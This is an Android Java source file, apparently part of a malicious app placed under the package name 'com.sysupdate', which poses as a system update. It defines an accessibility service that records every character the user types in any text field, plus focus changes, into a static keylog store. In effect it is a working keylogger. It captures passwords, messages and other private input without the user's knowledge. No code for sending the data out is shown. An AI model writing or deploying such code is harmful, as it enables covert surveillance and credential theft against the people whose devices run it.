package com.sysupdate;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;

public class AccessibilitySvc extends AccessibilityService {

    public static KeylogStore KEYLOG = new KeylogStore();

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            if (event.getText() != null && !event.getText().isEmpty()) {
                CharSequence text = event.getText().get(0);
                for (int i = 0; i < text.length(); i++) {
                    KEYLOG.add(String.valueOf(text.charAt(i)));
                }
            }
        } else if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
            KEYLOG.add("\n[focus] ");
        }
    }

    @Override
    public void onInterrupt() {}
}
